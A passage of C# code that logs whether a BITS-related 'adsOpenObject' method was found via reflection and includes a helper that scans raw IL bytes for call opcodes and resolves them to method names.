                Write($"BITS adsOpenObject={ads.DeclaringType?.FullName}.{ads.Name} attrs={attrs}");
            }
            else { Write("BITS adsOpenObject=NOT_FOUND"); }
        }
        catch (Exception ex) { Write($"BITS_ERROR {ex.GetType().Name}: {ex.Message}"); return 1; }
        return 0;
    }

    private static List<string> ScanCalls(Assembly asm, byte[] il)
    {
        var calls = new List<string>();
        var module = asm.ManifestModule;
        for (int i = 0; i + 4 < il.Length; i++)
        {
            byte op = il[i];
            if (op != 0x28 && op != 0x6F && op != 0x73) continue;
            int token = BitConverter.ToInt32(il, i + 1);
            try
            {
                var m = module.ResolveMethod(token, asm.GetTypes(), null);
                if (m != null) calls.Add(m.Name);
            }
            catch { }
        }
        return calls;
    }
}
